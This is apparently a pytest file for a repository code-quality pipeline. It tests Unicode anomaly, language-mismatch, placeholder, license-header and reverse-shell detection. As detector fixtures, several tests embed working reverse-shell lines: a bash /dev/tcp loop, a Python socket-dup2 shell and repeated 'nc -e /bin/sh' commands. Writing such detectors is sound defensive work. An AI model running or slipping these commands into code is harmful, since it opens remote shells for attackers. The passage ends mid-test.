"""Tests for the V2 repository code quality pipeline and its ported rule groups.

V1 stays covered by ``test_repository_code_quality_pipeline.py``; these tests pin the
V2-only behaviour (contextual characters, artifacts, language consistency, placeholder
implementations, license and reverse-shell candidate-then-confirm) plus the guarantee
that V1 does not pick any of it up. Every ambiguous rule verdict is a model candidate,
so the tests also pin that a rejected candidate produces no label at all.
"""

import re
from pathlib import Path

import pytest

from dingo.io.input import Data
from dingo.io.output.eval_detail import EvalDetail
from dingo.model.llm.code_quality.base_code_quality import execution_error
from dingo.model.llm.repository_code_quality import LLMRepositoryCodeQualityPipeline, LLMRepositoryCodeQualityPipelineV2
from dingo.model.llm.repository_code_quality.common import rules_input_content as input_content_rules
from dingo.model.llm.repository_code_quality.common.llm_repository_format_character_review import LLMRepositoryFormatCharacterReview
from dingo.model.llm.repository_code_quality.common.llm_repository_language_review import LLMRepositoryLanguageReview
from dingo.model.llm.repository_code_quality.common.llm_repository_license_review import LLMRepositoryLicenseReview
from dingo.model.llm.repository_code_quality.common.llm_repository_malware_review import LLMRepositoryReverseShellReview
from dingo.model.llm.repository_code_quality.common.llm_repository_placeholder_review import LLMRepositoryPlaceholderReview
from dingo.model.llm.repository_code_quality.common.rules_artifact import artifact_findings
from dingo.model.llm.repository_code_quality.common.rules_input_content import contextual_character_findings, contextual_format_character_candidates, input_content_findings
from dingo.model.llm.repository_code_quality.common.rules_language_consistency import language_consistency_candidates, language_consistency_findings
from dingo.model.llm.repository_code_quality.common.rules_license import HEAD_BYTE_LIMIT, license_candidates, license_findings, non_license_shapes
from dingo.model.llm.repository_code_quality.common.rules_malware import reverse_shell_candidates, reverse_shell_rule_findings
from dingo.model.llm.repository_code_quality.common.rules_placeholder_implementation import placeholder_confirmed_label, placeholder_implementation_candidates, placeholder_implementation_findings


def repository_data(content, **kwargs):
    values = {
        "track_id": "test-record",
        "source": "unit-test",
        "content": content,
        "language": "python",
    }
    values.update(kwargs)
    return Data(**values)


def _disable_repository_scanners(monkeypatch, pipeline):
    """CI 无 clamav/gitleaks 二进制——显式关闭扫描器。

    规则适配器 fail-fast 语义下扫描器启用即探测 capability，不可用直接
    报错；不测扫描器的用例必须显式关掉，不依赖宿主工具。
    """
    from dingo.config.input_args import EvaluatorLLMArgs

    monkeypatch.setattr(
        pipeline, "dynamic_config",
        EvaluatorLLMArgs(clamav_enabled=False, gitleaks_enabled=False),
    )


def test_contextual_character_anomaly_flags_format_private_and_unassigned():
    zwsp = contextual_character_findings(
        Data(content="value = 'a\u200bb'  # zero width\n", language="python", file_name="main.py")
    )
    reason = next(
        item["reason"] for item in zwsp
        if item["label"] == "Effectiveness.Contextual_Character_Anomaly"
    )
    assert "format=1" in reason

    private = contextual_character_findings(
        Data(content="label = 'x\ue000y'  # private use\n", language="python", file_name="main.py")
    )
    reason = next(
        item["reason"] for item in private
        if item["label"] == "Effectiveness.Contextual_Character_Anomaly"
    )
    assert "private_use_non_comment=1" in reason

    if input_content_rules._CURRENT_UNICODE_ASSIGNMENT_AVAILABLE:
        unassigned = contextual_character_findings(
            Data(content="text = 'a\u0378b'  # unassigned\n", language="python", file_name="main.py")
        )
        reason = next(
            item["reason"] for item in unassigned
            if item["label"] == "Effectiveness.Contextual_Character_Anomaly"
        )
        assert "unassigned=1" in reason


def test_contextual_character_exemptions_avoid_false_positives():
    bom = contextual_character_findings(Data(content="\ufeffpackage main\n", language="go", file_name="main.go"))
    assert "Effectiveness.Contextual_Character_Anomaly" not in {item["label"] for item in bom}

    soft_hyphen = contextual_character_findings(
        Data(content="Konfi\u00adguration und CO\u00adAngaben\n", language="markdown", file_name="README.md")
    )
    assert soft_hyphen == []

    emoji_zwj = contextual_character_findings(
        Data(content="family = '\U0001F468\u200d\U0001F466'  # emoji zwj\n", language="python", file_name="main.py")
    )
    assert "Effectiveness.Contextual_Character_Anomaly" not in {item["label"] for item in emoji_zwj}

    icon_font = contextual_character_findings(
        Data(content="# icon glyph map\nglyph = '\ue0a0'\n", language="python", file_name="icons/powerline.py")
    )
    assert "Effectiveness.Contextual_Character_Anomaly" not in {item["label"] for item in icon_font}

    abap_comment = contextual_character_findings(
        Data(content="* comment \ue000\nWRITE 1.\n", language="abap", file_name="report.abap")
    )
    assert "Effectiveness.Contextual_Character_Anomaly" not in {item["label"] for item in abap_comment}


AMBIGUOUS_FORMAT_CONTENT = "// summary with zero\u200bwidth marker\nint main() { return 0; }\n"


def test_contextual_format_characters_become_model_candidates():
    data = Data(content=AMBIGUOUS_FORMAT_CONTENT, language="cpp", file_name="main.cpp")
    # Neither a hard rule finding nor a report-only label: the model decides.
    assert input_content_findings(data) == []
    assert contextual_character_findings(data) == []
    candidates = contextual_format_character_candidates(data)
    assert len(candidates) == 1
    assert candidates[0]["codepoint"] == "U+200B"
    assert candidates[0]["name"] == "ZERO WIDTH SPACE"
    assert candidates[0]["context"] == "comment"
    assert (candidates[0]["line"], candidates[0]["column"]) == (1, 21)
    # Invisible characters are rendered so the model can see them.
    assert "<U+200B>" in candidates[0]["line_text"]
    assert "\u200b" not in candidates[0]["line_text"]


def test_pipeline_reports_ambiguous_format_character_only_when_the_model_confirms(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryFormatCharacterReview:
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Effectiveness.Contextual_Character_Anomaly"],
                reason=["zero-width space inside an identifier"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    result = LLMRepositoryCodeQualityPipelineV2.eval(
        repository_data(AMBIGUOUS_FORMAT_CONTENT, language="cpp", file_name="main.cpp")
    )
    assert result.applicable
    assert result.label == ["Effectiveness.Contextual_Character_Anomaly"]
    assert "zero-width space inside an identifier" in result.reason[0]
    assert "U+200B" in result.reason[0]
    assert result.score == 0


def test_pipeline_drops_ambiguous_format_character_the_model_rejects(monkeypatch):
    monkeypatch.setattr(
        LLMRepositoryCodeQualityPipelineV2, "_run_stage",
        classmethod(lambda cls, evaluator, input_data, config: reviewed(evaluator)),
    )
    result = LLMRepositoryCodeQualityPipelineV2.eval(
        repository_data(AMBIGUOUS_FORMAT_CONTENT, language="cpp", file_name="main.cpp")
    )
    assert result.applicable
    assert result.label == ["QUALITY_GOOD"]
    assert result.score == 1


APACHE_HEADER = (
    "/*\n"
    " * Copyright (C) 2014 The Android Open Source Project\n"
    " *\n"
    " * Licensed under the Apache License, Version 2.0 (the \"License\");\n"
    " * you may not use this file except in compliance with the License.\n"
    " * You may obtain a copy of the License at\n"
    " *\n"
    " *      http://www.apache.org/licenses/LICENSE-2.0\n"
    " */\n"
)


def test_language_consistency_flags_confirmed_mismatch_only():
    java = "package com.example;\n\nimport java.util.List;\n\npublic class Foo {\n}\n"
    mismatch = language_consistency_findings(repository_data(java, language="python", file_name="Foo.java"))
    assert [item["label"] for item in mismatch] == ["Effectiveness.Language_Content_Mismatch"]
    assert language_consistency_findings(repository_data(java, language="java", file_name="Foo.java")) == []
    candidates = language_consistency_candidates(
        repository_data("prose only\n", language="python", file_name="notes.md")
    )
    assert len(candidates) == 1
    assert candidates[0]["declared_language"] == "python"
    assert "document container" in candidates[0]["audit_reason"]
    assert candidates[0]["excerpts"]["head"].startswith("prose only")

    sql = "SELECT a, b FROM t WHERE c = 1;\nCREATE TABLE x (id INT);\n"
    assert language_consistency_findings(repository_data(sql, language="TSQL", file_name="q.sql")) == []
    assert language_consistency_candidates(repository_data(sql, language="TSQL", file_name="q.sql")) == []


def test_archive_and_rcs_artifacts_are_flagged():
    assert artifact_findings(repository_data("not code\n", file_name="libs/vendor.zip"))
    rcs = "head\t1.3;\naccess;\nsymbols;\ncomment\t@# @;\n"
    assert artifact_findings(repository_data(rcs, file_name="src/main.c,v"))
    assert artifact_findings(repository_data(rcs))
    assert artifact_findings(repository_data("int main() { return 0; }\n", file_name="main.c")) == []


def test_placeholder_implementations_split_todo_and_not_implemented():
    java = (
        "public class Stub {\n"
        "    public void run() {\n"
        "        // TODO Auto-generated method stub\n"
        "    }\n"
        "}\n"
    )
    todo = placeholder_implementation_findings(repository_data(java, file_name="Stub.java"))
    assert [item["label"] for item in todo] == ["Effectiveness.Todo_Empty_Implementation"]

    python = "class Worker:\n    def process(self, item):\n        raise NotImplementedError\n"
    not_implemented = placeholder_implementation_findings(repository_data(python, file_name="worker.py"))
    assert [item["label"] for item in not_implemented] == ["Effectiveness.NotImplemented_Placeholder"]

    abstract = "class BaseWorker:\n    def process(self, item):\n        raise NotImplementedError\n"
    assert placeholder_implementation_findings(repository_data(abstract, file_name="worker.py")) == []
    candidates = placeholder_implementation_candidates(repository_data(abstract, file_name="worker.py"))
    assert len(candidates) == 1
    assert candidates[0]["reason_code"] == "unconditional_not_implemented"
    assert candidates[0]["review_context"] == "abstract_python_contract"
    # The rule keeps the taxonomy: the model only says yes or no.
    assert placeholder_confirmed_label(candidates[0]) == "Effectiveness.NotImplemented_Placeholder"
    assert "class BaseWorker" in candidates[0]["declaration"]


def test_reverse_shell_combinations_match_yara_condition():
    bash = "#!/bin/sh\nexec 5<>/dev/tcp/10.0.0.1/4444\ncat <&5 | while read c; do $c; done\n"
    candidates = reverse_shell_candidates(repository_data(bash))
    assert len(candidates) == 1
    assert candidates[0]["indicators"] == ["/dev/tcp/", "/bin/sh"]
    assert candidates[0]["anchor_line"] == 2
    assert "/dev/tcp/10.0.0.1" in candidates[0]["excerpt"]
    assert [item["label"] for item in reverse_shell_rule_findings(candidates)] == ["Security.Reverse_Shell"]
    python = (
        "import os, socket, subprocess\n"
        "s = socket.socket()\n"
        "s.connect((host, port))\n"
        "os.dup2(s.fileno(), 0)\n"
        "subprocess.call(['sh'])\n"
    )
    assert reverse_shell_candidates(repository_data(python))
    assert reverse_shell_candidates(repository_data("print('hello /dev/tcp/ world')\n")) == []
    assert reverse_shell_rule_findings([]) == []


def test_reverse_shell_candidates_are_bounded():
    noisy = "".join(f"nc -e /bin/sh 10.0.0.{index} 4444\n" for index in range(40))
    candidates = reverse_shell_candidates(repository_data(noisy))
    assert len(candidates) <= 6
    assert all(len(candidate["excerpt"]) <= 1600 for candidate in candidates)
    windows = [(candidate["line_start"], candidate["line_end"]) for candidate in candidates]
    assert len(set(windows)) == len(windows)


def test_license_families_are_cleaning_targets():
    apache = license_findings(repository_data(APACHE_HEADER + "package x;\n", file_name="A.java"))
    assert [item["label"] for item in apache] == ["Security.License_Header"]
    assert "APACHE" in apache[0]["reason"]
    assert "lines 1-9" in apache[0]["reason"]
    assert "including embedded copyright lines" in apache[0]["reason"]

    mit = (
        "// Permission is hereby granted, free of charge, to any person obtaining a copy\n"
        "// of this software, to deal in the Software without restriction.\n"
    )
    assert "MIT" in license_findings(repository_data(mit, file_name="m.c"))[0]["reason"]

    spdx = license_findings(repository_data("/* SPDX-License-Identifier: MPL-2.0 */\nint x;\n", file_name="a.c"))
    assert "SPDX_IDENTIFIER" in spdx[0]["reason"]

    go_bsd = license_findings(repository_data(
        "// Use of this source code is governed by a BSD-style license that can be\n"
        "// found in the LICENSE file.\npackage main\n", file_name="main.go"))
    assert "GO_GOVERNED_BY" in go_bsd[0]["reason"]

    bsd = license_findings(repository_data(
        "/*\n"
        " * Redistribution and use in source and binary forms, with or without\n"
        " * modification, are permitted provided that the following conditions are met:\n"
        " */\nint x;\n", file_name="b.c"))
    assert "BSD_CLAUSES" in bsd[0]["reason"]

    rust_dual = license_findings(repository_data(
        "// Licensed under either of Apache License, Version 2.0 or MIT license at your option.\n"
        "// This file may not be copied, modified, or distributed except according to those terms.\n"
        "fn main() {}\n", language="rust", file_name="lib.rs"))
    assert "RUST_DUAL" in rust_dual[0]["reason"]
    # Both lines of the dual-licence notice form one legal block.
    assert "lines 1-2" in rust_dual[0]["reason"]

    cc = license_findings(repository_data(
        "# This work is licensed under a Creative Commons Attribution 4.0 International License.\n"
        "value = 1\n", file_name="d.py"))
    assert "CREATIVE_COMMONS" in cc[0]["reason"]


def test_public_license_family_and_short_notices_are_covered():
    """The 18 families the annotation standard enumerates, in short and long form."""
    cases = {
        "MPL": ("# This Source Code Form is subject to the terms of the Mozilla Public License, v. 2.0\nvalue = 1\n", "m.py"),
        "EPL": ("# Made available under the terms of the Eclipse Public License v2.0\nvalue = 1\n", "e.py"),
        "CDDL": ("/* Subject to the terms of the Common Development and Distribution License. */\nint x;\n", "c.java"),
        "WTFPL": ("// DO WHAT THE FUCK YOU WANT TO PUBLIC LICENSE\nint x;\n", "w.c"),
        "ISC": ("/* Permission to use, copy, modify, and distribute this software for any\n"
                " * purpose with or without fee is hereby granted.\n */\nint x;\n", "i.c"),
        "ZLIB": ("/* Permission is granted to anyone to use this software for any purpose,\n"
                 " * subject to the following restrictions:\n"
                 " * 1. The origin of this software must not be misrepresented.\n */\nint x;\n", "z.c"),
        "LGPL": ("// This library is free software; you can redistribute it and/or modify it\n"
                 "// under the terms of the GNU Lesser General Public License as published by\n"
                 "// the Free Software Foundation, version 2.1.\nint x;\n", "l.c"),
        "AGPL": ("/* This program is free software: you can redistribute it and/or modify\n"
                 " * it under the terms of the GNU Affero General Public License as published by\n"
                 " * the Free Software Foundation, version 3.\n */\nint x;\n", "a.c"),
        "BOOST": ("// Distributed under the Boost Software License, Version 1.0.\nint x;\n", "b.cpp"),
        "PSF": ("# Python Software Foundation License\nvalue = 1\n", "p.py"),
        "OFL": ("/* This Font Software is licensed under the SIL Open Font License, Version 1.1. */\nx = 1;\n", "f.css"),
        "NCSA": ("// University of Illinois/NCSA Open Source License\nint x;\n", "n.c"),
        "EUPL": ("// Licensed under the EUPL, Version 1.2 or later.\nint x;\n", "u.cpp"),
        "UPL": ("# The Universal Permissive License (UPL), Version 1.0 applies\nvalue = 1\n", "o.py"),
        "OSL": ("# This work is licensed under the Open Software License 3.0\nvalue = 1\n", "s.py"),
        "CECILL": ("// This software is governed by the CeCILL license under French law\nint x;\n", "c.cpp"),
        # The generic "<Name> Public License" catch-all for families nothing named above.
        "PUBLIC_LICENSE": ("// This file is released under the terms of the Beer Public License.\nint x;\n", "p.c"),
        "UNLICENSE": ("// This is free and unencumbered software released into the public domain.\nint x;\n", "d.c"),
    }
    for family, (header, file_name) in cases.items():
        findings = license_findings(repository_data(header, file_name=file_name))
        assert findings, family
        assert family in findings[0]["reason"], family
        assert findings[0]["label"] == "Security.License_Header", family


def test_license_block_span_covers_every_comment_style():
    matlab = (
        "% permutationTest(sample1, sample2)\n"
        "%\n"
        "% 2015-11-26 First version\n"
        "%\n"
        "% This program is free software: you can redistribute it and/or modify\n"
        "% it under the terms of the GNU General Public License as published by\n"
        "% the Free Software Foundation, either version 3 of the License.\n"
        "x = 1;\n"
    )
    candidate = license_candidates(repository_data(matlab, language="matlab", file_name="t.m"))[0]
    assert candidate["families"] == ["GPL"]
    # The unrelated docstring above stays out of the cleaning span; only the separator
    # comment lines and the licence text itself are absorbed.
    assert (candidate["line_start"], candidate["line_end"]) == (5, 7)

    php = (
        "<?php\n"
        "/*\n"
        "Dragon Go Server\n"
        "Copyright (C) 2001 Erik Ouchterlony\n"
        "\n"
        "This program is free software: you can redistribute it and/or modify\n"
        "it under the terms of the GNU Affero General Public License as\n"
        "published by the Free Software Foundation, either version 3 of the License.\n"
        "*/\n"
        "function f() {}\n"
    )
    candidate = license_candidates(repository_data(php, language="php", file_name="m.php"))[0]
    assert (candidate["line_start"], candidate["line_end"]) == (2, 9)

    lua = (
        "--[[\n"
        "Copyright (C) 2008 Byron James Johnson\n"
        "\n"
        "Tankbobs is free software: you can redistribute it and/or modify\n"
        "it under the terms of the GNU General Public License as published by\n"
        "the Free Software Foundation, either version 3 of the License.\n"
        "]]\n"
        "local x = 1\n"
    )
    candidate = license_candidates(repository_data(lua, language="lua", file_name="w.lua"))[0]
    assert (candidate["line_start"], candidate["line_end"]) == (1, 7)

    ruby = (
        "=begin\n"
        "Copyright (C) 2013 Carl P. Corliss\n"
        "\n"
        "This program is free software; you can redistribute it and/or modify\n"
        "it under the terms of the GNU General Public License as published by\n"
        "the Free Software Foundation; either version 2 of the License.\n"
        "=end\n"
        "puts 1\n"
    )
    candidate = license_candidates(repository_data(ruby, language="ruby", file_name="p.rb"))[0]
    assert (candidate["line_start"], candidate["line_end"]) == (1, 7)
    assert "GNU General Public License" in candidate["excerpt"]


def test_license_document_candidates_cover_the_whole_file():
    body = (
        "MIT License\n"
        "\n"
        "Copyright (c) 2020 Example\n"
        "\n"
        "Permission is hereby granted, free of charge, to any person obtaining a copy\n"
        "of this software, to deal in the Software without restriction.\n"
    )
    candidate = license_candidates(repository_data(body, language="text", file_name="LICENSE"))[0]
    assert candidate["license_document"] is True
    assert (candidate["line_start"], candidate["line_end"]) == (1, 6)
    assert candidate["families"] == ["MIT"]

    unrecognised = repository_data("Project licence terms.\n", language="text", file_meta={"file_path": "repo/COPYING.txt"})
    candidate = license_candidates(unrecognised)[0]
    assert candidate["families"] == ["LICENSE_FILE"]
    assert candidate["family_matched"] is True


def test_non_license_shapes_stay_silent():
    """The four negative classes of the standard never become candidates."""
    copyright_only = repository_data(
        "/* Copyright (C) 2014 The Android Open Source Project. All rights reserved. */\npackage x;\n",
        file_name="A.java",
    )
    assert license_findings(copyright_only) == []
    assert license_candidates(copyright_only) == []

    restrictive = repository_data(
        "/* Confidential. No license is granted. May not be copied. */\npackage x;\n",
        file_name="A.java",
    )
    assert license_findings(restrictive) == []
    assert license_candidates(restrictive) == []

    # A pointer to an external file grants nothing, so it is not escalated either: V2 has
    # no human-review tier.
    reference = repository_data("// See the LICENSE file for details.\npackage x;\n", file_name="A.java")
    assert license_findings(reference) == []
    assert license_candidates(reference) == []

    tag = repository_data("# license: MIT\nprint(1)\n", file_name="m.py")
    assert license_findings(tag) == []
    assert license_candidates(tag) == []

    disclaimer = repository_data("/* THE SOFTWARE IS PROVIDED AS IS, WITHOUT WARRANTY. */\nint x;\n", file_name="d.c")
    assert license_candidates(disclaimer) == []

    seek_authorization = repository_data(
        "/* Use requires prior written permission; contact legal@example.com. */\nint x;\n", file_name="s.c")
    assert license_candidates(seek_authorization) == []

    trove = repository_data(
        'classifiers=[\n    "License :: OSI Approved :: GNU General Public License v3 (GPLv3)",\n]\n',
        file_name="setup.py",
    )
    assert license_candidates(trove) == []

    json_tag = repository_data('{\n  "name": "x",\n  "license": "MIT"\n}\n', language="json", file_name="pkg.json")
    assert license_candidates(json_tag) == []

    trap = repository_data(
        "class LicenseManager:\n    def validate_license(self, plate):\n        return bool(plate)\n",
        file_name="license_manager.py",
    )
    assert license_findings(trap) == []
    assert license_candidates(trap) == []


def test_non_license_shapes_are_reported_for_diagnostics():
    """The diagnostic helper names the negative shape without turning it into a finding."""
    assert non_license_shapes(repository_data(
        "/* Copyright (C) 2014 AOSP. All rights reserved. */\nint x;\n", file_name="a.c")) == ["copyright_only"]
    assert non_license_shapes(repository_data(
        "/* Confidential. No license is granted. */\nint x;\n", file_name="a.c")) == [
        "restrictive_or_confidential", "rights_withheld"]
    assert non_license_shapes(repository_data(
        "// See the LICENSE file for details.\nint x;\n", file_name="a.c")) == ["license_pointer_or_tag"]


def test_license_wording_without_a_head_comment_block_is_not_a_header():
    """Prose, markup payload and manifest assignments have no legal block to strip."""
    readme = "# Project\n\nIntro text.\n\n## License\n\nThis project is licensed under the MIT License.\n"
    assert license_candidates(repository_data(readme, language="markdown", file_name="README.md")) == []

    html = "<html><body><p>Released under the Apache License, Version 2.0.</p></body></html>\n"
    assert license_candidates(repository_data(html, language="html", file_name="index.html")) == []

    constant = 'const banner = "Licensed under the Apache License, Version 2.0";\nprint(banner)\n'
    assert license_candidates(repository_data(constant, language="javascript", file_name="b.js")) == []

    rst = "Title\n=====\n\n:License: Creative Commons Attribution-ShareAlike 3.0 Unported\n"
    assert license_candidates(repository_data(rst, language="rst", file_name="q.rst")) == []

    podspec = "Pod::Spec.new do |s|\n  s.license = 'Apache License, Version 2.0'\nend\n"
    assert license_candidates(repository_data(podspec, language="ruby", file_name="A.podspec")) == []


def test_head_window_follows_the_annotated_byte_scope():
    notice = "/* SPDX-License-Identifier: Apache-2.0 */\n"
    assert license_candidates(repository_data(notice + "int x;\n", file_name="a.c"))

    # The annotation standard scopes a header to the first 6144 bytes, so the same notice
    # buried under body text is body content rather than a strippable header.
    filler = "".join("// filler line describing the implementation in detail\n" for _ in range(200))
    deep = repository_data(filler + notice + "int x;\n", file_name="a.c")
    assert len(filler.encode()) > HEAD_BYTE_LIMIT
    assert license_candidates(deep) == []


def test_withholding_wording_suppresses_grant_only_candidates():
    withheld = repository_data(
        "// No license is granted; permission may be requested from the authors.\nint x;\n", file_name="g.c")
    assert license_candidates(withheld) == []

    # A family signature survives withholding wording: real Rust dual-licence and Red Hat
    # trademark notices pair an explicit grant with restrictive sentences.
    rust = repository_data(
        "// Licensed under either of Apache License, Version 2.0 or MIT license at your option.\n"
        "// This file may not be copied, modified, or distributed except according to those terms.\n",
        language="rust", file_name="lib.rs")
    candidate = license_candidates(rust)[0]
    assert candidate["family_matched"] is True
    assert "rights_withheld" in non_license_shapes(rust)


def test_granting_statement_without_family_signature_is_a_candidate():
    granted = repository_data(
        "// This file is released under the MIT license.\nint main() { return 0; }\n",
        language="cpp", file_name="main.cpp",
    )
    candidate = license_candidates(granted)[0]
    assert candidate["families"] == ["LICENSE_GRANT"]
    assert candidate["family_matched"] is False
    assert "released under the MIT license" in candidate["matched"]
    # No family signature, so the deterministic verdict stays silent and the candidate
    # can never fail open into a cleaning label.
    assert license_findings(granted) == []

    vendored = repository_data(
        "/*\n * Vendored dependencies:\n *   vendor/jquery.min.js is released under the MIT License.\n */\n"
        "int main() { return 0; }\n",
        language="cpp", file_name="main.cpp",
    )
    # Grant wording about another work is a candidate the model stage must adjudicate.
    assert license_candidates(vendored)[0]["family_matched"] is False


def test_metadata_field_carrying_a_clause_is_a_candidate():
    """A structured field is judged on its clause, not on the field shape."""
    record = repository_data(
        '{\n'
        '    "copyright": "Copyright (c) 2017, 2022, Oracle Corporation",\n'
        '    "license": "Licensed under the Universal Permissive License v 1.0",\n'
        '    "wlst_type": "ResourceManagement"\n'
        '}\n',
        language="json", file_name="ResourceManagement.json",
    )
    candidate = license_candidates(record)[0]
    assert candidate["family_matched"] is True
    # The copyright line inside the same legal block is removed with it, and the unrelated
    # field below survives.
    assert (candidate["line_start"], candidate["line_end"]) == (2, 3)


@pytest.mark.parametrize("language, file_name, content", [
    ("PLSQL", "orders.pks", "CREATE TABLE orders (id NUMBER);\nSELECT id FROM orders;\n"),
    ("Cuda", "add.cu", "template <typename T>\n__global__ void add(T* a) { a[0] += 1; }\nstd::vector<float> host;\n"),
    ("Haxe", "Main.hx", "package game;\nimport haxe.ds.StringMap;\nclass Main { static function main() {} }\n"),
    ("HTML+PHP", "list.phtml", "<ul><?php foreach (array(1, 2) as $x) { echo $x; } ?></ul>\n"),
    ("Luau", "add.luau", "local M = require(script.M)\nlocal function add(a: number)\n  return a\nend\n"),
    ("M", "XUS.m", "XUS ;SIGNON\n ;;8.0;KERNEL;**1,2**\n S X=$$NOW^XLFDT\n D INIT^XUS1\n Q\n"),
    ("HiveQL", "events.hql", "CREATE TABLE events (id INT) STORED AS ORC;\nSELECT id FROM events;\n"),
    ("AspectJ", "Log.aj", "package app;\nimport org.aspectj.lang.JoinPoint;\npublic aspect Log {}\n"),
    ("Blade", "list.blade.php", "<?php $x = array(1, 2); ?>\n@foreach ($x as $y) {{ $y }} @endforeach\n"),
    ("Octave", "f.m", "function y = f(x)\n  g = @(t) t + 1;\n  y = g(x);\nend\n"),
    ("Sage", "ring.sage", "class Ring:\n    pass\n\ndef square(x):\n    return x^2\n"),
    ("Snakemake", "Snakefile", "class Paths:\n    pass\n\ndef inputs(w):\n    return w.x\n\nrule all:\n    input: inputs\n"),
    ("Raku", "main.raku", "use lib 'lib';\nmy $x = 1;\nsay $x;\n"),
])
def test_shared_syntax_does_not_confirm_a_language_mismatch(language, file_name, content):
    assert language_consistency_findings(repository_data(content, language=language, file_name=file_name)) == []


def test_unrelated_language_is_still_a_confirmed_mismatch():
    java = "package game;\nimport java.util.List;\npublic class Main {}\n"
    for language in ("PLSQL", "Cuda", "Snakemake"):
        findings = language_consistency_findings(repository_data(java, language=language, file_name="Main"))
        assert [item["label"] for item in findings] == ["Effectiveness.Language_Content_Mismatch"]


def test_language_adjustments_silence_dialect_and_suffix_collisions():
    sql = "SELECT a, b FROM t WHERE c = 1;\nCREATE TABLE x (id INT);\n"
    assert language_consistency_findings(repository_data(sql, language="PLpgSQL", file_name="m.sql")) == []
    assert language_consistency_candidates(repository_data(sql, language="PLpgSQL", file_name="m.sql")) == []

    cmake = "cmake_minimum_required(VERSION 3.17)\nproject(foo LANGUAGES CXX)\n"
    assert language_consistency_candidates(repository_data(cmake, language="CMake", file_name="CMakeLists.txt")) == []

    jsx_only = "function openNav() {\n  return 1;\n}\nconst menu = 2;\n"
    assert language_consistency_candidates(repository_data(jsx_only, language="JavaScript", file_name="nav.js")) == []
    assert language_consistency_candidates(repository_data(jsx_only, language="TSX", file_name="nav.tsx")) == []


REVERSE_SHELL_SCRIPT = (
    "#!/bin/sh\n"
    "exec 5<>/dev/tcp/10.0.0.1/4444\n"
    "cat <&5 | while read -r command; do $command >&5 2>&1; done\n"
)


def reviewed(evaluator):
    return EvalDetail(metric=evaluator.__name__, status=False, score=1, label=["QUALITY_GOOD"], reason=["reviewed"])


def test_pipeline_surfaces_new_deterministic_labels(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLicenseReview:
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Security.License_Header"], reason=["Apache boilerplate header"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(APACHE_HEADER + "package x;\n", language="java", file_name="A.java")
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert "Security.License_Header" in result.label


def test_pipeline_confirms_license_and_reverse_shell_candidates(monkeypatch):
    seen = {}

    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLicenseReview:
            seen["license"] = getattr(input_data, "repository_license_candidates")
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Security.License_Header"], reason=["Apache boilerplate header"],
            )
        if evaluator is LLMRepositoryReverseShellReview:
            seen["reverse_shell"] = getattr(input_data, "repository_reverse_shell_candidates")
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Security.Reverse_Shell"], reason=["shell bound to a remote socket"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(APACHE_HEADER + REVERSE_SHELL_SCRIPT, language="sh", file_name="run.sh")
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert seen["license"][0]["families"] == ["APACHE"]
    assert seen["reverse_shell"][0]["indicators"] == ["/dev/tcp/", "/bin/sh"]
    assert "Security.License_Header" in result.label
    assert "Security.Reverse_Shell" in result.label
    license_reason = result.reason[result.label.index("Security.License_Header")]
    assert "Apache boilerplate header" in license_reason
    assert "spans lines 1-9" in license_reason


def test_pipeline_drops_candidates_the_model_rejects(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLicenseReview:
            return EvalDetail(
                metric=evaluator.__name__, status=False, score=1,
                label=["QUALITY_GOOD"],
                reason=["CVRF legal note is payload, not a strippable file header."],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    payload = (
        '{\n'
        '  "text": "The CVRF data is provided under the Creative Commons License 4.0 (CC-BY-4.0).",\n'
        '  "title": "Terms of Use"\n'
        '}\n'
    )
    data = repository_data(payload, language="json", file_name="CVE-2013-6406.json")
    assert license_candidates(data)
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert "Security.License_Header" not in result.label
    # A rejected candidate is dropped entirely: no report-only fallback label.
    assert not any("License" in label for label in result.label)

    shell_data = repository_data(REVERSE_SHELL_SCRIPT, language="sh", file_name="test_helper.sh")
    shell_result = LLMRepositoryCodeQualityPipelineV2.eval(shell_data)
    assert "Security.Reverse_Shell" not in shell_result.label


def test_pipeline_keeps_rule_verdict_when_confirmation_stage_fails(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator in (LLMRepositoryLicenseReview, LLMRepositoryReverseShellReview):
            return execution_error(evaluator.__name__, "ConvertJsonError")
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(APACHE_HEADER + REVERSE_SHELL_SCRIPT, language="sh", file_name="run.sh")
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert "Security.License_Header" in result.label
    assert "Security.Reverse_Shell" in result.label
    assert "REVIEW_EXECUTION_ERROR.license" in result.label
    assert "REVIEW_EXECUTION_ERROR.reverse_shell" in result.label
    assert result.applicable is False


V2_ONLY_LABELS = {
    "Effectiveness.Contextual_Character_Anomaly",
    "Effectiveness.Archive_Artifact",
    "Effectiveness.Language_Content_Mismatch",
    "Effectiveness.Todo_Empty_Implementation",
    "Effectiveness.NotImplemented_Placeholder",
    "Security.License_Header",
    "Security.Reverse_Shell",
    "Security.ClamAV_Detection",
}


def test_v1_stays_on_its_frozen_checks():
    """V1 is a version snapshot: the ported checks must not leak into it."""
    zero_width = repository_data(
        "value = 'a\u200bb'  # zero width\nprint('hello world')\n", language="python", file_name="main.py"
    )
    assert contextual_character_findings(zero_width)
